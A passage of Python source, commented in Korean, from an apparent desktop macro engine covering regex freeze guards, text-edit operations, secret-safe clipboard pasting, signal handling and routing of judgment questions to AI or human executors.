                (a{1,10})+ 갈래 10 -> 💥 폭주       (a{2,3})+  갈래 2 -> 정상
                                                   (a{3})+    갈래 1 -> 정상
            """
            step = repeat_at(pos)
            if step:
                return step
            if pos < length and pattern[pos] == "{":
                brace = re.match(r"\{(\d+),(\d+)\}", pattern[pos:])
                if brace:
                    low, high = int(brace.group(1)), int(brace.group(2))
                    if high - low + 1 >= 3:
                        return len(brace.group(0))
            return 0

        while index < length:
            char = pattern[index]
            if char == "\\":
                index += 2               # 이스케이프된 글자는 기호가 아니다
                continue
            if in_class:
                in_class = char != "]"
                index += 1
                continue
            if char == "[":
                in_class = True
            elif char == "(":
                depth_has_repeat.append(False)
            elif char == ")":
                inner = depth_has_repeat.pop() if len(depth_has_repeat) > 1 else False
                outer = repeat_at(index + 1)
                if inner and outer:
                    return pattern[max(0, index - 12):index + 1 + outer]
                if inner or outer:
                    depth_has_repeat[-1] = True
            else:
                step = inner_repeat_at(index)
                if step:
                    depth_has_repeat[-1] = True
                    index += step
                    continue
            index += 1
        return None

    @staticmethod
    def _duplicate_alternation(pattern):
        """`(a|a)*`처럼 **똑같은 갈래가 둘 있는 반복 묶음**이면 그 자리를, 없으면 None.

        갈래가 겹치면 정규식이 같은 글자를 어느 쪽으로 읽을지 매번 두 갈래로 나뉘고,
        그것이 바깥 반복과 곱해져 폭주한다. 일반적인 '겹침' 판별은 불가능하지만,
        **글자 그대로 같은 갈래**는 싸게 잡을 수 있고 실측에서 이것만 터졌다:

            (a|a)*  💥 폭주        (a|aa)+  정상     (cat|dog)+  정상
            (a|a)+  💥 폭주        (a|ab)+  정상     (a|b)*      정상

        반복이 안 붙은 `(a|a)`는 느릴 이유가 없으므로 건드리지 않는다."""
        for m in re.finditer(r"\(([^()]*\|[^()]*)\)([*+]|\{\d*,\})", pattern):
            갈래 = [b for b in m.group(1).split("|")]
            if len(갈래) != len(set(갈래)):
                return m.group(0)
        return None

    @staticmethod
    def _first_number(text):
        """글자 속 **첫 번째 숫자**를 float으로. 없으면 None.

        천 단위 쉼표와 음수·소수를 함께 다룬다("합계 -12,340.5원" -> -12340.5).
        쉼표를 무조건 지우면 "1,2,3" 같은 목록이 123이 되므로, 쉼표는 세 자리씩
        끊긴 자리에 있을 때만 자릿점으로 본다.

        다른 나라 화면(4차 점검): 전각 숫자("１，２３４円")는 바꿔 읽고, 회계의 △는 음수, 글자 바로 뒤 '-'는 빼기가 아니라
        이음표("A-1234" → 1234)다. 이 PC의 소수점이 쉼표면(독일·프랑스 등) "1.234,56" → 1234.56."""
        text = unicodedata.normalize("NFKC", str(text)).replace("△", "-").replace("\u2212", "-")
        if window_utils.decimal_separator() == ",":
            group, point = r"\.", ","
        else:
            group, point = ",", r"\."
        pattern = (rf"(?:(?<![\w-])-)?(?:\d{{1,3}}(?:{group}\d{{3}})+(?:{point}\d+)?|\d+(?:{point}\d+)?)")
        match = re.search(pattern, text)
        if not match:
            return None
        raw = match.group(0)
        if point == ",":
            raw = raw.replace(".", "").replace(",", ".")
        else:
            raw = raw.replace(",", "")
        try:
            return float(raw)
        except ValueError:
            return None

    def _text_edit(self, action):
        var_name = str(action.get("var_name") or "").strip()
        label = action.get("name") or "텍스트 가공"
        if not var_name:
            self._step_failed(action, "결과를 저장할 변수 이름이 비어 있습니다",
                                 ValueError("var_name"), once_key=f"textedit_novar:{label}")
            return

        op = action.get("op") or "trim"
        if op not in self._TEXT_OPS:
            self._step_failed(action, f"'{label}': 알 수 없는 텍스트 연산입니다: {op}",
                                 ValueError(op), once_key=f"textedit_op:{op}")
            return

        # ✂️ 결과는 변수에 담긴다 - 변수에 값 저장·변수 조작처럼 비밀(${비밀:…}·비밀 입력)이 든 칸은 펼치지 않고 그 액션에서 멈춘다(r26).
        # 예전엔 펼쳐서 손질했다: 잘라내기·나누기·뽑기·대문자는 비밀번호 일부나 바뀐 모양이 그대로 변수(💾 매크로 파일·
        # 화면의 변수 칸)에 남았고, 통째 같은 값만 ●●●●로 가려졌다(상태줄엔 원래 값이 찍혔다).
        for key in ("source_text", "find", "replace_with", "pattern"):
            if self._refuses_secret_into_variable(
                    action.get(key), var_name=var_name, label=label,
                    once_key=f"textedit_secret:{label}"):
                self._capture_refused(action, label, "보안 키(${비밀:…})는 텍스트 가공으로 변수에 저장할 수 없습니다.")
                return

        source = self._expand_placeholders(action.get("source_text") or "", label=label)
        if len(source) > self.TEXT_MAX_INPUT:
            # 조용히 잘라내면 뒤쪽이 사라진 줄 모르고 결과를 믿게 된다.
            self._step_failed(action, 
                f"'{label}': 다룰 텍스트가 너무 깁니다"
                f" ({len(source):,}자, 한도 {self.TEXT_MAX_INPUT:,}자)",
                ValueError("too_long"), once_key=f"textedit_long:{label}")
            return

        try:
            value, matched = self._apply_text_op(op, source, action)
        except Exception as exc:
            self._step_failed(action, f"'{label}': 텍스트를 다루지 못했습니다({op})", exc,
                                 once_key=f"textedit_fail:{label}")
            return

        if not matched:
            # **못 찾은 것을 조용히 빈 값으로 만들지 않는다.** 그러면 뒤따르는 조건이
            # 전부 "빈 값"으로 판단되며 매크로가 엉뚱하게 흘러간다 - 변수에 값 저장이 실패했을
            # 때와 같은 원칙이다. 무엇을 할지는 사용자가 고른다.
            on_no_match = action.get("on_no_match") or "keep"
            outcome = {"keep": "변수를 그대로 둠", "empty": "빈 값으로 둠"}.get(
                on_no_match, "매크로 정지")
            if self.update_status:
                self.update_status(f"✂️ '{label}': 찾는 것이 없습니다 ({outcome}).")
            self._record_failure(
                "text_no_match",
                f"'{label}': 다룰 텍스트에서 찾는 것을 찾지 못했습니다.",
                detail=f"연산={op}, 재료=\"{source[:80]}\"",
                outcome=outcome, action=action)
            if on_no_match == "stop":
                self.is_running = False
                raise MacroTriggerException()
            if on_no_match == "keep":
                return
            value = 0.0 if op in self._TEXT_OPS_NUMERIC else ""

        self.variables[var_name] = value
        self._mark_variable_changed(var_name)
        shown = self.format_variable_value(value)
        shown = shown_text(shown)
        if self.update_status:
            self.update_status(f"✂️ {var_name} := \"{shown}\"")

    def _apply_text_op(self, op, source, action):
        """(결과값, 찾았는가) 를 돌려준다.

        '찾았는가'가 False인 것은 **실패가 아니라 "해당 없음"**이다 - 정규식이 안 맞았거나
        자를 자리가 없었던 경우다. 진짜 오류(잘못된 정규식 등)는 예외로 나간다."""
        if op == "trim":
            return source.strip(), True
        if op == "upper":
            return source.upper(), True
        if op == "lower":
            return source.lower(), True
        if op == "length":
            return float(len(source)), True

        if op == "number":
            number = self._first_number(source)
            return (number, True) if number is not None else (0.0, False)

        if op == "count":
            needle = self._expand_placeholders(action.get("find") or "")
            if not needle:
                raise ValueError("셀 텍스트가 비어 있습니다.")
            return float(source.count(needle)), True

        if op == "replace":
            needle = self._expand_placeholders(action.get("find") or "")
            replacement = self._expand_placeholders(action.get("replace_with") or "")
            if not needle:
                raise ValueError("변경할 텍스트가 비어 있습니다.")
            if action.get("use_regex"):
                pattern = self._compile_user_pattern(needle, action, source)
                # 원문에서 틀을 만든다 - 펼쳐진 결과로 만들면 변수 값 안의 `\1`까지
                # 되찾기로 해석된다(_regex_replacement_from 주석 참고).
                template = self._regex_replacement_from(
                    action.get("replace_with") or "", action.get("name") or "")
                try:
                    result, hits = pattern.subn(template, source)
                except re.error as exc:
                    # 파이썬의 원문 오류는 영어다("invalid group reference 1"). 어느 칸이
                    # 문제인지 모르면 사용자는 정규식 쪽만 들여다보게 된다.
                    raise ValueError(
                        f"변경해 입력할 텍스트가 올바르지 않습니다: {replacement} ({exc}). "
                        f"`\\1`은 찾을 텍스트의 괄호 번호를 가리킵니다 — 그 번호의 괄호가 "
                        f"정규식에 있는지 확인하세요.") from exc
            else:
                hits = source.count(needle)
                result = source.replace(needle, replacement)
            # **"바꾼 결과가 원문과 같다"와 "찾을 것이 없었다"는 다른 일이다.** 공백을
            # 하나로 줄이는 것처럼 이미 정돈된 글자는 바꿔도 그대로인데, 이것을 "해당
            # 없음"으로 보면 기본 설정("변수를 그대로 둠") 때문에 변수에 **이전 값**이
            # 남는다 - 사용자는 방금 손질한 값이 들어 있다고 믿는다.
            return result, hits > 0

        if op == "extract":
            raw = self._expand_placeholders(action.get("pattern") or "")
            if not raw:
                raise ValueError("추출할 정규식이 비어 있습니다.")
            pattern = self._compile_user_pattern(raw, action, source)
            group = action.get("group", 0)
            try:
                group = int(group)
            except (TypeError, ValueError):
                group = 0
            if action.get("extract_all"):
                if group > (pattern.groups or 0):
                    # 한 개만 뽑을 때와 같은 잣대다. 여기서 그냥 넘기면 빈 줄만 잔뜩
                    # 담기고도 "찾았다"로 넘어가, 무엇이 틀렸는지 알 길이 없다.
                    raise ValueError(
                        f"괄호 {group}번이 정규식에 없습니다(괄호는 {pattern.groups}개).")
                # 번호의 뜻은 하나만 뽑을 때와 같다(0 = 찾은 전체).
                picked = [match.group(group) or "" for match in pattern.finditer(source)]
                return "\n".join(picked), bool(picked)
            match = pattern.search(source)
            if not match:
                return "", False
            if group > (match.re.groups or 0):
                raise ValueError(
                    f"괄호 {group}번이 정규식에 없습니다(괄호는 {match.re.groups}개).")
            return match.group(group) or "", True

        if op == "substring":
            start = self._int_or(action.get("start"), 0)
            length = action.get("length")
            if start < 0:
                start = max(0, len(source) + start)   # 음수는 뒤에서부터
            count = 0 if length in (None, "") else self._int_or(length, 0)
            if count < 0:
                # 조용히 뒤쪽을 잘라내면("abcdef", -2 -> "abcd") 사용자는 두 글자를
                # 가져온 줄로 믿는다. 칸 이름이 "몇 글자"이므로 음수는 뜻이 없다.
                raise ValueError(f"'몇 글자'는 0 이상이어야 합니다: {length}")
            result = source[start:] if count == 0 else source[start:start + count]
            return result, bool(result)

        if op == "split":
            separator = self._split_separator(action)
            index = action.get("index", 0)
            if "\n" in separator and "\r" not in separator:
                source = source.replace("\r\n", "\n")      # 클립보드·파일의 줄바꿈은 흔히 \r\n이다
            parts = source.split(separator) if separator else source.split()
            if str(index).lower() == "all":
                # 목록은 **줄바꿈으로 나눈 글자**로 둔다. 새 변수 종류를 만들지 않으므로
                # 저장 형식이 안 바뀌고, QR 여러 개를 담을 때 이미 쓰는 방식과 같다.
                return "\n".join(parts), bool(parts)
            index = self._int_or(index, 0)
            if index < 0:
                index = len(parts) + index
            if 0 <= index < len(parts):
                return parts[index], True
            return "", False

        raise ValueError(f"알 수 없는 텍스트 연산입니다: {op}")

    @staticmethod
    def _replacement_template(text):
        """정규식 바꾸기에서 **바꿔 넣을 글자**를 파이썬 치환 틀로 만든다.

        역슬래시는 글자 그대로 둔다 - `C:\\new폴더`를 적었는데 `\\n`이 줄바꿈이 되면
        사용자는 영문을 모른다. 다만 `\\1`~`\\9`는 살려 둔다: 정규식 바꾸기의 쓸모
        절반이 "찾은 조각을 자리만 바꿔 다시 넣기"(예: 2026-08-23 -> 08/23/2026)인데,
        그걸 막으면 정규식을 켤 이유가 거의 없어진다.
        """
        escaped = text.replace("\\", "\\\\")
        return re.sub(r"\\\\([1-9])", r"\\\1", escaped)

    def _regex_replacement_from(self, raw, label=""):
        """정규식 바꾸기의 "바꿔 넣을 글자"를 치환 틀로 만든다.

        **사용자가 직접 적은 `\\1`만 되찾기로 살린다.** `${변수}`에서 펼쳐 나온 글자에
        `\\1`이 들어 있으면 그건 데이터지 지시가 아니다 - 살려두면 화면에서 읽어온
        글자가 정규식 명령으로 해석된다(자격증명 참조를 한 번만 훑는 것과 같은 이유).
        게다가 그 정규식에 그런 괄호가 없으면 바꾸기가 통째로 실패한다(실측).

        그래서 사람이 적은 조각과 변수에서 온 조각을 갈라서, 뒤쪽은 통째로 글자로 만든다.
        """
        parts = []
        last = 0
        for match in PLACEHOLDER_RE.finditer(raw):
            parts.append(self._replacement_template(raw[last:match.start()]))
            value = self._expand_placeholders(match.group(0), label=label)
            parts.append(value.replace("\\", "\\\\"))   # 값은 처음부터 끝까지 글자다
            last = match.end()
        parts.append(self._replacement_template(raw[last:]))
        return "".join(parts)

    def _compile_user_pattern(self, raw, action, source=""):
        if len(raw) > self.TEXT_MAX_PATTERN:
            raise ValueError(f"정규식이 너무 깁니다(한도 {self.TEXT_MAX_PATTERN}자).")
        if len(source) > self.TEXT_MAX_REGEX_INPUT:
            raise ValueError(
                f"정규식으로 다루기에는 텍스트가 너무 깁니다"
                f" ({len(source):,}자, 한도 {self.TEXT_MAX_REGEX_INPUT:,}자).")
        risky = self._nested_quantifier(raw)
        if risky:
            # 여기서 통과시키면 앱이 통째로 얼어붙는다(_nested_quantifier 위 주석 참고).
            # 무엇이 문제인지와 고치는 법을 함께 준다 - "정규식 오류"만 띄우면 사용자는
            # 자기 식의 어디가 문제인지 알 방법이 없다.
            raise ValueError(
                f"반복 안에 또 반복이 있어 실행하지 않았습니다: …{risky}… "
                f"텍스트가 조금만 길어져도 몇 분씩 실행되어 프로그램 전체가 정지합니다. "
                f"안쪽이나 바깥쪽 중 한 곳의 반복 기호(*, +)를 삭제하세요"
                f" (예: (a+)+ → a+).")
        겹친갈래 = self._duplicate_alternation(raw)
        if 겹친갈래:
            # 같은 갈래가 둘이면 정규식이 매번 두 갈래로 나뉘고, 그것이 바깥 반복과
            # 곱해져 위와 똑같이 앱을 얼린다(실측: `(a|a)*`에 30글자면 몇 분).
            raise ValueError(
                f"똑같은 선택지가 둘 있어 실행하지 않았습니다: …{겹친갈래}… "
                f"텍스트가 조금만 길어져도 몇 분씩 실행되어 프로그램 전체가 정지합니다. "
                f"겹치는 선택지 하나를 삭제해주세요 (예: (a|a)* → a*).")
        flags = 0 if action.get("case_sensitive") else re.IGNORECASE
        try:
            return re.compile(raw, flags)
        except re.error as exc:
            # 파이썬의 원문 오류는 영어라 여기서 무엇이 문제인지 앞에 붙여 준다.
            raise ValueError(f"정규식이 올바르지 않습니다: {raw} ({exc})") from exc

    @staticmethod
    def _split_separator(action):
        raw = action.get("separator")
        if raw in (None, ""):
            return ""          # 빈 값이면 공백(스페이스·탭·줄바꿈) 아무거나로 나눈다
        # 화면에서는 줄바꿈이나 탭을 직접 못 적는다. 스크립트와 같은 표기를 받아 준다.
        return (str(raw).replace("\\n", "\n").replace("\\t", "\t")
                .replace("\\r", "\r"))

    @staticmethod
    def _int_or(value, fallback):
        try:
            return int(float(value))
        except (TypeError, ValueError):
            return fallback

    def _paste_text(self, action, bg):
        source = action.get("source", "text")
        label = action.get("name") or "텍스트 붙여넣기"
        if source == "file":
            path = self._expand_placeholders(action.get("path") or "", label=label).strip()
            if not path:
                raise ValueError("붙여넣을 파일 경로가 비어 있습니다.")
            text = self._read_text_file(path, action.get("encoding"), 4 * 1024 * 1024)
            if len(text) > 4 * 1024 * 1024:
                raise ValueError("붙여넣을 파일은 4MB 이하여야 합니다.")
            # 파일 **내용**은 펼치지 않는다. 남이 만든 문서에 우연히 들어 있는 `${...}`가
            # 이 PC의 변수나 자격증명으로 바뀌어 나가면 안 된다 - 경로만 펼친다.
        elif source == "text":
            # 여기가 "화면에서 읽은 값을 다른 곳에 입력한다"가 실제로 성립하는 자리다.
            # 도움말과 이 액션의 안내문은 처음부터 `${변수}`를 약속하고 있었는데 정작
            # 바꿔주는 코드가 없어서, 담아둔 값을 꺼내 쓸 방법이 아예 없었다.
            text = self._expand_placeholders(action.get("text") or "", label=label, secret_inputs=True)
        else:
            raise ValueError(f"알 수 없는 붙여넣기 원본입니다: {source}")

        sensitive = source == "text" and self._mentions_secret(action.get("text") or "")
        if not bg:
            # 클립보드에 넣기 **전에** 본다 - 엉뚱한 창이면 비밀값을 클립보드에 올리지도 않는다.
            # 비밀값은 창에 묶지 않은 사이클에서도 맨 앞 창을 본다(_guard_secret_paste).
            if sensitive:
                self._guard_secret_paste()
            else:
                self._guard_bound_input()
        self._note_input_target(bg[0] if bg else None, paste=True)
        # 비밀값이면 클립보드 기록(Win+V)·클라우드·휴대폰 동기화·감시 프로그램이 건너뛰게 표시하고, 붙여넣은 뒤 비운다.
        # 보통 글도 Win+V 기록·클라우드에서는 뺀다(4차 점검 B5). 실행이 끝나면 사용자의 클립보드를 되돌린다.
        self._save_user_clipboard()
        sequence = (self._set_clipboard_text(text, sensitive=True) if sensitive
                    else self._set_clipboard_text(text, private=True))
        if sequence:
            self._clip_seq_seen = sequence      # 이 붙여넣기 뒤 복사 없이 '변수에 값 저장'을 하면 '복사 안 됨'(4차 점검 A5)
            self._clip_own_seq = sequence
        try:
            if bg:
                self._send_input(window_utils.send_background_key, bg[0], "v", ["ctrl"])
            else:
                self._send_input(keyboard.press_and_release, "ctrl+v")
        finally:
            # 붙여넣기 직전에 멈춰도(_send_input) 클립보드에 올린 비밀값은 지운다.
            if sensitive:
                self._forget_secret_clipboard(sequence)
        if self.update_status:
            # 조사를 낱말에 붙여 둔다. "텍스트을"이 되지 않게.
            label = "파일 내용을" if source == "file" else "텍스트를"
            self.update_status(f"📋 {label} 붙여넣었습니다.")

    # ── 📨 외부 프로그램 신호 ──────────────────────────────────────
    # 다른 프로그램이 "끝났다/실패했다"를 직접 알려주는 창구. 받은 것은 여기 보관해 두었다가
    # 조건이 꺼내 쓴다.
    #
    # **보관이 반드시 필요하다.** 매크로가 프로그램을 켜고 트리거를 준비하는 사이에 그 프로그램이
    # 이미 끝나버리는 것이 드문 일이 아니라 기본 상황이다. 그때 신호를 버리면 매크로는 이미
    # 지나간 일을 영원히 기다린다.
    def receive_signal(self, name, status="ok", message=""):
        """바깥에서 신호를 받아 보관함에 넣는다. 넣었으면 True.

        **지금 매크로에 없는 이름은 무시한다.** 옛날 스크립트나 다른 매크로용 신호가 흘러들어와
        엉뚱한 트리거를 발동시키는 것을 막는다(인증 대신 이 방식을 택한 이유는 로컬 서버가
        어차피 통째로 열려 있어 이 창구만 잠가봐야 의미가 없기 때문이다).
        """
        name = (name or "").strip()
        if not name:
            return False
        if status not in ("ok", "error"):
            if self.update_status:
                self.update_status(
                    f"📨 잘못된 신호 상태를 무시했습니다: '{status}' (ok 또는 error 필요)")
            return False
        known = {c.get("signal_name", "") for c in self.conditions
                 if c.get("cond_type") == "signal"}
        if name not in known:
            if self.update_status:
                self.update_status(f"📨 모르는 신호를 무시했습니다: '{name}'")
            return False
        self._signal_inbox[name] = {
            "status": status,
            "message": message or "",
            "at": self._now(),
        }
        if self.update_status:
            tail = f" — {message}" if message else ""
            self.update_status(f"📨 신호 받음: '{name}' ({status}){tail}")
        return True

    def clear_signals(self):
        """보관함을 비운다. **매크로를 시작할 때 부른다** — 어제 온 신호가 오늘 발동하면 안 된다."""
        self._signal_inbox = {}

    def receive_agent_decision(self, checkpoint_id, detected=None, message="", values=None, *,
                               value=None, status="decided", executor=None):
        """지금 이 엔진을 막고 있는 판단 하나에 답한다(어느 판단 실행기든 이 한 길로 온다).

        boolean 판단은 예전처럼 `detected`로, 다른 형식은 `value`로 답한다. 답의 형식 검사는
        엔진이 판단을 마무리할 때 judgment.validate_answer로 **한 번 더** 한다 - 창구가 미리
        걸러도 엔진이 받은 값이 계약에 맞는지는 엔진이 보증한다."""
        checkpoint_id = str(checkpoint_id or "").strip()
        with self._agent_decision_lock:
            active = self._active_agent_checkpoint
            if not active or active.get("checkpoint_id") != checkpoint_id:
                return False
            if status not in judgment.STATUSES or status in ("unavailable", "timeout"):
                # 창구가 보낼 수 있는 실패는 '판단 못 함'과 '실행기 오류'뿐이다. 실행기 없음·시간
                # 초과는 엔진만 안다 - 밖에서 그렇게 말하면 실행기 오류로 본다.
                status = "provider_error"
            answer = value
            if active.get("output", {}).get("type", "boolean") == "boolean" and value is None:
                answer = detected if isinstance(detected, bool) else None
            self._agent_decisions[checkpoint_id] = {
                "status": status, "value": answer, "message": str(message or ""),
                "values": dict(values or {}), "executor": executor or active.get("executor"),
            }
            self._agent_decision_event.set()
        return True

    def _publish_agent_checkpoint(self, payload, executor=None):
        """요청(또는 해제 None)을 고른 판단 실행기의 창구로 보낸다."""
        callback = {"connected_agent": self.agent_checkpoint_callback,
                    "human": self.human_judgment_callback,
                    **(self.cli_judgment_callbacks or {})}.get(executor or "connected_agent")
        if callback:
            callback(payload)

    def _judgment_options(self, output):
        """choice 후보를 지금 값으로 펼친다(`${후보}`처럼 실행 중 만든 값도 후보가 될 수 있다).
        펼친 뒤 비거나 겹치면 그 판단은 물을 수 없다 - (None, 문제)."""
        if output.get("type") != "choice":
            return None, None
        options = []
        for raw in output.get("options") or []:
            expanded = self._expand_placeholders(str(raw), label="AI 판단 후보", allow_secrets=False)
            if not isinstance(expanded, str) or not expanded.strip():
                return None, f"후보 '{raw}'이(가) 빈 값으로 펼쳐졌습니다"
            options.append(expanded)
        if len(set(options)) != len(options):
            return None, "펼친 후보에 같은 값이 두 번 있습니다"
        return options, None

    def _agent_cannot_see(self, executor):
        """보안 키 보관함을 읽지 못해 연결된 AI에게 질문을 보여 줄 수 없고(server.py _withhold_agent_answer), 대신 물을 질문 창이 있나."""
        gap = getattr(self, "secret_gap_callback", None)
        return bool(executor == "connected_agent" and self.human_judgment_callback is not None and gap is not None and gap())

    def _connected_agent_ready(self):
        if not self.agent_checkpoint_callback:
            return False
        check = self.connected_agent_available
        try:
            return True if check is None else bool(check())
        except Exception:
            return False

    def _cli_judgment_ready(self, name):
        """창 없는 터미널 AI 실행기(claude_cli·codex_cli)를 지금 쓸 수 있나. 단계에 적힌 이름만 묻는다 -
        여기서 확인하는 것은 창구가 붙었고, 설정에서 켰고, 설치·로그인돼 있는가다."""
        if not (self.cli_judgment_callbacks or {}).get(name):
            return False
        check = self.cli_judgment_available
        try:
            return True if check is None else bool(check(name))
        except Exception:
            return False

    def _file_appears(self, path, seconds=5.0):
        """저장은 조금 늦게 끝난다 - 잠깐 기다려 본다. 멈추면(F10) 바로 끝낸다."""
        import os
        for _ in range(int(seconds * 5)):
            if os.path.exists(path):
                return True
            if not self.is_running:
                return True         # 정지는 실패가 아니다
            time.sleep(0.2)
        return os.path.exists(path)

    @staticmethod
    def _judgment_window_box(photo_window):
        """판단 사진을 찍을 창의 지금 사각형 → (사각형, 문제). 고정 좌표와 달리 창이 옮겨져도 따라간다.
        못 찾으면 전체 화면으로 넓히지 않는다 - 볼 필요 없는 창까지 AI 회사로 나가면 안 된다."""
        import window_utils
        title = str(photo_window.get("title") or "").strip()
        matches = window_utils.find_windows(title, photo_window.get("process") or None)
        boxes = [(m["hwnd"], box) for m, box in ((m, window_utils.window_rect(m["hwnd"])) for m in matches)
                 if box and box[0] > -20000]
        if len(boxes) != 1:
            why = "찾지 못했습니다" if not boxes else f"{len(boxes)}개 찾았습니다"
            return None, f"판단 스크린샷을 캡처할 창 '{title}'을(를) {why}. 대상 창을 하나만 열어 두세요"
        return {"hwnd": boxes[0][0], "box": boxes[0][1]}, None

    # 판단 단계에 이름을 적어 고르는 창 없는 AI. 꺼져 있거나 로그인이 안 되면 목록에서 빠진다.
    HEADLESS_EXECUTORS = ("claude_cli", "codex_cli", "local_ai")

    def _cli_judgment_limited(self, name):
        """창 없는 AI가 💳 사용 한도로 쉬고 있으면 풀리는 때(초), 아니면 None."""
        check = getattr(self, "cli_judgment_limited", None)
        if not callable(check):
            return None
        try:
            until = check(name)
        except Exception:
            return None
        try:
            return float(until) if until and float(until) > time.time() else None
        except (TypeError, ValueError):
            return None

    @staticmethod
    def _limited_text(limited):
        return ", ".join(f"{judgment.EXECUTOR_LABELS.get(n, n)}은(는) 사용 한도에 도달해 "
                         f"{time.strftime('%H:%M', time.localtime(until))}까지 사용할 수 없습니다" for n, until in limited.items())

    def _note_skipped_judge_executors(self, cond, executors, ready, limited=None):
        """골라 둔 창 없는 AI를 쓸 수 없어 건너뛰면 알린다(테스터 점검 N3). 예전엔 말없이 다음(보통 사람)에게 가서,
        Claude·Codex에 맡긴 줄 알았는데 사람이 답한 것을 테스터가 몰랐다. 같은 판단 자리는 실행마다 한 번만 알린다."""
        skipped = [n for n in executors if n in self.HEADLESS_EXECUTORS and n not in ready]
        if not skipped:
            return
        noted = getattr(self, "_judge_skip_noted", None)
        if not isinstance(noted, set):
            noted = self._judge_skip_noted = set()
        key = (str(cond.get("agent_checkpoint_id") or cond.get("name") or ""), tuple(skipped))
        if key in noted:
            return
        noted.add(key)
        limited = limited or {}
        names = ", ".join(judgment.EXECUTOR_LABELS.get(n, n) for n in skipped if n not in limited)
        where = "다음 실행기에게 질문합니다" if ready else "질문할 곳이 없습니다"
        why = f"판단 '{cond.get('name') or '이름 없음'}': "
        if names:
            why += (f"{names}을(를) 지금 사용할 수 없어 건너뜁니다({where}). "
                    "⚙️ 설정 → AI 연결 → 창 없이 질문에서 켜고 설치·로그인 상태를 확인하세요")
        if limited:
            why += (" / " if names else "") + (f"{self._limited_text(limited)} - 건너뜁니다({where}). "
                                               "확인하지 않았으니 🧮 AI 질문 상한에도 세지 않습니다")
        if self.update_status:
            self.update_status(f"🤖 {why}.")
        self._note_run_issue("warn", "judge_executor_unavailable", why)

    def _fail_judgment(self, cond, res):
        """판단을 못 했다 - '아니오'가 아니다. 실패 요약에 남기고 매크로를 멈춘다."""
        prompt = cond.get("agent_prompt") or judgment.DEFAULT_PROMPT
        why = judgment.failure_text(res, prompt)
        if self.update_status:
            self.update_status(f"⚠️ {why}. 정지합니다.")
        self._record_failure(
            f"judgment_{res['status']}", why,
            detail={"판단": cond.get("name") or "",
                    "판단 실행기": judgment.EXECUTOR_LABELS.get(res.get("executor"), res.get("executor") or "없음"),
                    "출력 형식": judgment.output_of(cond).get("type")},
            outcome="매크로 정지", mark=[cond.get("name"), cond.get("agent_prompt")])
        self.is_running = False

    # 목록에 다음 실행기가 있을 때 연결된 AI의 답을 기다리는 시간. AI 앱이 켜져만 있고 대화 중이
    # 아니면 아무도 답하지 않는다(MCP는 AI에게 먼저 알릴 수 없다) - 그때 다음(보통 사람)에게 넘긴다.
    AGENT_ANSWER_WAIT = 60.0

    def _request_judgment(self, cond, timeout=0.0, *, internal_output=None):
        """판단 단계 하나를 실행한다 → JudgmentResult(judgment.result).

        실행을 누가 시작했는지는 보지 않는다. 단계에 적힌 판단 실행기 순서에서 **지금 창구가 붙은**
        실행기에게 차례로 묻는다. 앞 실행기가 답을 못 하면(판단 못 함·실행기 오류·형식 틀림, 연결된 AI는
        AGENT_ANSWER_WAIT초 안에 답이 없을 때) 목록의 다음 실행기에게 넘긴다 - "연결된 AI → 사람"이
        "AI가 안 되면 사람"이라는 뜻으로 돌게. 목록 밖 실행기로는 넘어가지 않는다. 하나도 없으면
        'unavailable', 마지막 실행기도 못 하면 그 실패를 돌려준다. timeout(트리거 제한 시간)은 전체에 걸린다.
        정지(사용자·다른 이유)로 끝나면 None(실패가 아니라 그냥 멈춘 것).

        internal_output: 엔진이 스스로 묻는 질문(실패하면 물어보기)의 출력. 답을 변수에 담지 않고
        판단 기록(졸업 제안)에도 남기지 않는다."""
        checkpoint_id = str(cond.get("agent_checkpoint_id") or cond.get("name") or "agent").strip()
        fixed = None if internal_output else self._fixed_judgment(cond)
        if fixed is not None:
            return self._use_fixed_judgment(cond, *fixed)
        try:
            output = internal_output or judgment.normalize_output(cond.get("agent_output"))
            executors = judgment.normalize_executors(cond.get("agent_executors"))
        except judgment.JudgmentSpecError as exc:
            return judgment.result("invalid", problem=f"판단 설정 오류: {exc}")
        problem = None if internal_output else judgment.store_problem(output, self.variables)
        if problem:
            return judgment.result("invalid", problem=problem)
        options, problem = self._judgment_options(output)
        if problem:
            return judgment.result("invalid", problem=problem)
        windows = {"connected_agent": self.agent_checkpoint_callback if self._connected_agent_ready() else None,
                   "human": self.human_judgment_callback}
        # 💳 사용 한도로 쉬는 창 없는 AI는 묻지 않고 건너뛴다(물어도 바로 '한도'로 돌아온다). 예전엔 고른 뒤에 실패해,
        # 실제로는 한 번도 묻지 않았는데 🧮 AI 질문 상한(이번 실행·오늘 몫)이 줄었다 - 무한 반복 매크로가 한도로 쉬는
        # 사이에 오늘 몫을 다 써 버렸다(2026-11-25 디버깅 실측: 판단 5번, 실제 호출 0번, 셈 5번).
        # '풀릴 때까지 기다렸다 다시 묻기'를 켠 판단은 그대로 맡긴다 - 기다린 뒤 실제로 한 번 묻는다.
        limited = {} if cond.get("agent_quota_wait") else {
            name: until for name in executors if name in self.HEADLESS_EXECUTORS
            for until in [self._cli_judgment_limited(name)] if until}
        ready = [name for name in executors
                 if (windows.get(name) or self._cli_judgment_ready(name)) and name not in limited]
        self._note_skipped_judge_executors(cond, executors, ready, limited)
        if not ready:
            where = (" — 창 없이 질문하는 AI는 ⚙️ 설정 → AI 연결 → 창 없이 질문에서 켜고 설치·로그인 상태를 확인하세요"
                     if any(n in self.HEADLESS_EXECUTORS for n in executors) else "")
            if limited:
                where = (" — " + self._limited_text(limited)
                         + ". 사용자 등 다른 실행기를 함께 지정하거나, 판단에서 '풀릴 때까지 대기한 뒤 다시 질문'을 켜세요")
            return judgment.result("unavailable", problem=(
                "이 판단에 지정된 실행기(" + ", ".join(judgment.EXECUTOR_LABELS[n] for n in executors)
                + ") 중 지금 연결된 것이 없습니다" + where))
        executor = ready[0]
        choices = judgment.choices_of(cond)
        payload = {
            "checkpoint_id": checkpoint_id,
            "condition_name": cond.get("name", checkpoint_id),
            # 질문 글의 `${변수}`는 지금 값으로 펼쳐 보낸다 - 사람 질문 창에 `${상품명}`이 글자 그대로 보였다.
            # 자격증명은 펼치지 않는다(allow_secrets=False - 질문은 화면·AI 회사로 나가는 글이다).
            "prompt": self._expand_placeholders(
                cond.get("agent_prompt") or judgment.DEFAULT_PROMPT, label=cond.get("name") or "AI 판단",
                allow_secrets=False),
            "prompt_template": cond.get("agent_prompt") or judgment.DEFAULT_PROMPT,
            "choices": list(choices),
            "output": judgment.public_output(output, options=options),
            "executor": executor,
            # 변수 값은 **질문에 적은 것만** 보낸다(창 없는 AI와 같은 규칙). 예전엔 판단마다 변수 전체 - 파일·웹에서
